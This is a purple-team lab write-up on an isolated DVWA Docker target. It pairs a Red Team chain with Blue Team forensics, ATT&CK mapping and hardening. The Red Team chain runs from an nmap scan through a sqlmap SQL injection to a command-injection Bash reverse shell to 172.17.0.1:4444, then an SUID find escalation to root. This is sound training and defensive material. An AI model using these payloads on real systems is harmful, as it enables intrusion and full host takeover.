# DVWA — Red Team → Blue Team (Lab Writeup)

A full **purple-team** exercise on **DVWA** (Damn Vulnerable Web Application) run in an isolated Docker lab: first a **Red Team** pentest that goes from a network scan to `root`, then a **Blue Team** investigation that reconstructs the whole attack from the packet capture and system logs, and hardens the host so it can't happen again.

The point is the *fil rouge* **Red → Blue**: every offensive step leaves a trace, and every trace maps to a detection and a fix.

> ⚠️ **Scope & ethics.** Performed on a self-built, **isolated** Docker lab (`172.17.0.0/24`, host-only) for cybersecurity training only. DVWA is intentionally vulnerable. Nothing here targets a real system. Values shown (IPs, container id, hashes) belong to that throwaway lab; the only thing redacted is any plaintext account password.

---

## 0. Lab setup

| Host | IP | Role |
|------|-----|------|
| Attacker (Kali) | `172.17.0.1` | Kali Linux — nmap, searchsploit, sqlmap, Metasploit, tshark, Lynis |
| Target (DVWA) | `172.17.0.2` | Docker container `vulnerables/web-dvwa` (Apache 2.4.25 / PHP / MariaDB) |

```bash
sudo docker run -d -p 80:80 --name dvwa vulnerables/web-dvwa
sudo tcpdump -i docker0 -w ~/preuves_tp1.pcap   # capture everything for the Blue Team phase
```

A VMware snapshot (`Avant_TP1`) and a continuous packet capture (`preuves_tp1.pcap`) are taken **before** the attack, so the Blue Team phase has evidence to work from.

---

# Part A — Red Team (offensive)

## A.1 Reconnaissance

```bash
sudo nmap -sS -sV -p- 172.17.0.0/24
nmap -sV --script=banner 172.17.0.2
```

The target `172.17.0.2` exposes **Apache httpd 2.4.25 (Debian)** on `80/tcp` (MariaDB on 3306 is container-internal).

![nmap service/banner scan of the target](images/01-nmap-banner.png)

## A.2 Vulnerability prioritisation

```bash
searchsploit apache 2.4.25
```

Correlating the banner with the local exploit DB flags **CVE-2019-0211** (Apache 2.4.17–2.4.38 local privilege escalation via `apache2ctl graceful` / logrotate, exploit `linux/local/46676.php`). Prioritised because it is **CVSS 7.8**, **EPSS ~60 %**, and listed in **CISA KEV** (actively exploited).

![searchsploit result for Apache 2.4.25](images/02-searchsploit-cve.png)

## A.3 SQL injection (DVWA, security = low)

```bash
sqlmap -u "http://localhost/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session>; security=low" --batch --dbs
```

Parameter **`id`** is injectable via *boolean-based blind*, *error-based*, *time-based blind* and *UNION query*. Databases `dvwa` and `information_schema` are extracted.

![sqlmap confirming the injectable id parameter](images/03-sqlmap-sqli.png)

## A.4 Initial access — command injection → reverse shell

A Metasploit handler listens, and the DVWA **Command Injection** module delivers a Bash reverse shell:

```bash
msfconsole -q -x "use exploit/multi/handler; set payload cmd/unix/reverse_bash; \
  set LHOST 172.17.0.1; set LPORT 4444; run"

# payload entered in DVWA "Command Injection":
127.0.0.1; bash -c 'bash -i >& /dev/tcp/172.17.0.1/4444 0>&1'
```

A shell opens as the unprivileged web user **`www-data` (uid=33)**. Internal enumeration follows:

```bash
id ; uname -a ; cat /proc/net/arp      # gateway 172.17.0.1
find / -perm -4000 2>/dev/null         # hunt SUID binaries
```

![reverse shell as www-data + SUID enumeration](images/04-reverse-shell-enum.png)

## A.5 Privilege escalation — SUID `find` (GTFOBins)

`/usr/bin/find` carries the **SUID** bit, so it runs as its owner `root`. Per [GTFOBins](https://gtfobins.github.io/gtfobins/find/):

```bash
/usr/bin/find . -exec /bin/bash -p \; -quit
id    # uid=33(www-data) ... euid=0(root)
```

![SUID find exploitation → euid=0(root)](images/05-suid-find-root.png)

> From an unauthenticated web app to **root**, with no CVE actually exploited — just an injectable input plus a stray SUID bit.

## A.6 MITRE ATT&CK (attacker view)

| Step | Tactic | Technique |
|------|--------|-----------|
| Recon | Reconnaissance | **T1595.002** Active Scanning: Vulnerability Scanning (nmap) |
| Initial access | Initial Access | **T1190** Exploit Public-Facing Application (SQLi + command injection) |
| Execution | Execution | **T1059.004** Command & Scripting Interpreter: Unix Shell (reverse bash → `172.17.0.1:4444`) |
| Discovery | Discovery | **T1016 / T1083** Network & File Discovery (`/proc/net/arp`, SUID hunt) |
| Priv-esc | Privilege Escalation | **T1548.001** Setuid/Setgid abuse (`/usr/bin/find` → root) |

---

# Part B — Blue Team (defensive)

The attacker restores the snapshot and switches hats. All evidence is the `preuves_tp1.pcap` capture plus system logs.

## B.1 Chain of custody

Evidence is isolated read-only in `~/cases/` and sealed with SHA-256 before any analysis (so integrity is provable):

```bash
mkdir -p ~/cases && cp ~/preuves_tp1.pcap ~/cases/capture.pcap
sha256sum ~/cases/capture.pcap
```

![chain of custody — ~/cases + sha256sum](images/06-forensics-sha256.png)

## B.2 Timeline from the packet capture (`tshark`)

```bash
# Nmap SYN scan
tshark -r capture.pcap -Y "tcp.flags.syn==1 && tcp.flags.ack==0 && tcp.dstport==80" -T fields -e frame.time -e ip.src -e ip.dst
# HTTP requests + User-Agent (reveals Nmap NSE, sqlmap)
tshark -r capture.pcap -Y "http.request" -T fields -e frame.time -e ip.src -e http.request.method -e http.request.uri -e http.user_agent
# the RCE POSTs and the C2 channel
tshark -r capture.pcap -Y 'http.request.method=="POST" && http.request.uri contains "exec"' -T fields -e frame.time -e urlencoded-form.value
tshark -r capture.pcap -Y "tcp.port==4444" -T fields -e frame.time -e ip.src -e tcp.srcport -e ip.dst -e tcp.dstport
```

Reconstructed incident timeline:

| Time (UTC) | Event | Evidence |
|-----------|-------|----------|
| 17:32 | Nmap SYN scan | burst of `SYN` with no `ACK`; `User-Agent: Nmap Scripting Engine` on `/sdk`, `/HNAP1` |
| 17:36 | Banner enumeration | 2nd NSE scan identifies `Apache/2.4.25 (Debian)` |
| 17:41 | DVWA access | `GET/POST /login.php`, `GET /setup.php` (Firefox) |
| 17:54 | SQL injection | 182 `GET /vulnerabilities/sqli/?id=1…`, `User-Agent: sqlmap`, `UNION ALL SELECT` |
| 18:07 | Command injection (RCE) | 5 `POST /vulnerabilities/exec/` with reverse-shell payloads |
| 18:07–19:01 | C2 / reverse shell | outbound TCP from `172.17.0.2` to `172.17.0.1:4444` (ephemeral ports) |
| (sys log) | Privilege use | `pam_unix(sudo:session): session opened for user root(uid=0)` in `journalctl` |

## B.3 MITRE ATT&CK (defender view)

| Step | Technique | Detection evidence |
|------|-----------|--------------------|
| Scan | T1595.002 | fast SYN packets + Nmap NSE HTTP signature in pcap |
| Web exploit | T1190 | `User-Agent: sqlmap`, `UNION ALL SELECT`, `bash -c` in POST bodies |
| Shell | T1059.004 | child `/bin/bash -i` under `www-data` (uid=33) |
| C2 | **T1571** Non-Standard Port | bidirectional TCP to `172.17.0.1:4444` |
| Priv-esc | T1548.001 | active SUID bit `-rwsr-xr-x` on `/usr/bin/find` |

## B.4 Static qualification of the suspect binary

The `find` binary is copied out of the container and qualified **without executing it**:

```bash
sudo docker cp dvwa:/usr/bin/find ~/cases/sample_find.bin
sha256sum ~/cases/sample_find.bin && file ~/cases/sample_find.bin && ls -la ~/cases/sample_find.bin
```

`setuid ELF 64-bit … stripped`, permissions `-rwsr-xr-x root root`. **Verdict:** legitimate GNU `find` (a LOLBin/GTFOBin), not malware — abused through a configuration drift (the SUID bit). **Immediate action:** `chmod u-s /usr/bin/find`.

## B.5 Hardening + Lynis before/after

Baseline with `lynis audit system --quick`, then three fixes, then re-audit:

**1 — SSH hardening** (`/etc/ssh/sshd_config.d/99-hardening.conf`):
```
PermitRootLogin no
PasswordAuthentication no
MaxAuthTries 3
X11Forwarding no
ClientAliveInterval 300
```
**2 — Least privilege (SUID & cron):**
```bash
sudo docker exec -u root dvwa chmod u-s /usr/bin/find   # revoke the abused SUID bit
sudo chmod 600 /etc/crontab
```
**3 — Host firewall (UFW):**
```bash
sudo ufw default deny incoming && sudo ufw default allow outgoing
sudo ufw allow 22/tcp && sudo ufw enable
```

| Lynis indicator | Before | After |
|-----------------|--------|-------|
| Hardening Index | 64 / 100 | 65 / 100 |
| Tests performed | 274 | 278 (+4 firewall) |
| Warnings | 2 | 1 |
| Host firewall (UFW) | disabled | active (deny incoming) |

## B.6 Prioritised findings (CVSS v3.1)

| # | Finding | CVSS | Remediation |
|---|---------|------|-------------|
| 1 | Command injection (RCE) on `/vulnerabilities/exec/` | **9.8 Critical** | strict input validation (IPv4 allow-list), remove `exec`/shell calls, run the container read-only |
| 2 | SUID bit on `/usr/bin/find` | **7.8 High** | audit SUID (`find / -perm -4000`), remove stray bits, least privilege |
| 3 | SQLi + outdated Apache 2.4.25 (CVE-2019-0211 / KEV) | **7.8 High** | prepared statements (PDO), patch Apache/PHP, hide banners (`ServerTokens Prod`) |

---

## Red → Blue, in one table

| Attack step (Red) | Trace it left (Blue) | Fix |
|-------------------|----------------------|-----|
| nmap scan | SYN burst + Nmap NSE UA in pcap | firewall / scan detection |
| sqlmap SQLi | `User-Agent: sqlmap`, `UNION ALL SELECT` | prepared statements, WAF |
| command injection → reverse shell | `POST /exec/` payloads, TCP to `:4444` | input validation, egress filtering |
| SUID `find` → root | `-rwsr-xr-x` on `/usr/bin/find` | `chmod u-s`, SUID audit |

**Takeaway:** every offensive action is observable. Continuous monitoring (`tshark`, `journalctl`) plus methodical hardening (UFW, SSH, SUID revocation, Lynis) detects and neutralises this whole chain.

---

## Defense in depth

```
[Attacker 172.17.0.1]
   │  1. Perimeter   — UFW (deny incoming) + scan/C2 (:4444) detection
   │  2. Application — Apache logs / WAF: block sqlmap UA, UNION/RCE patterns
   │  3. System      — revoke stray SUID, SSH hardening, Lynis audit
   ▼
[Kernel / root]
```

## References

- DVWA — https://github.com/digininja/DVWA
- GTFOBins (`find`) — https://gtfobins.github.io/gtfobins/find/
- CVE-2019-0211 — Apache HTTP Server privilege escalation
- MITRE ATT&CK — T1595.002, T1190, T1059.004, T1548.001, T1571
- Tools: nmap · searchsploit · sqlmap · Metasploit · tshark · Lynis · UFW
